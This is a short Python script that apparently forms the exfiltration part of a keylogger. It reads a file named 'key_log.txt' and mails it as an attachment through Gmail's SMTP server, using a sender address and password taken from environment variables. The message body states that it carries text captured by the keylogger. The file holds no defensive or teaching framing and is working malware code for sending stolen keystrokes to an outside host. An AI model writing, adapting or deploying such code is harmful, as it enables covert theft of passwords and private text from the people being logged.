from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
import smtplib, os
from dotenv import load_dotenv
load_dotenv()


def create_mail_body(from_email, to_email, keys_information, subject, body):
    msg = MIMEMultipart()
    msg['From'], msg['To'], msg['Subject'] = from_email, to_email, subject
    msg.attach(MIMEText(body, 'plain'))
    f = open(keys_information, 'rb')
    mimeb = MIMEBase('application', 'octet-stream')
    mimeb.set_payload((f).read())
    encoders.encode_base64(mimeb)
    mimeb.add_header('Content-Disposition', "attachment; filename= %s" % f)
    msg.attach(mimeb)
    return msg


def start_smtp(msg, from_email, from_password, to_email):
    s = smtplib.SMTP('smtp.gmail.com', 587)
    s.starttls()
    s.login(from_email, from_password)
    text = msg.as_string()
    s.sendmail(from_email, to_email, text)
    s.quit()


def send_mail():
    from_password = os.environ["FROM_EMAIL_PASSWORD"]
    from_email = os.environ["FROM_EMAIL"]
    to_email = os.environ["TO_EMAIL"]
    keys_information = "key_log.txt"

    subject = "Testing Mail Delivery"
    body = "The text captured by the keylogger is attached below."

    mail_body = create_mail_body(from_email, to_email, keys_information, subject, body)
    start_smtp(mail_body, from_email, from_password, to_email)



if __name__ == "__main__":
    send_mail()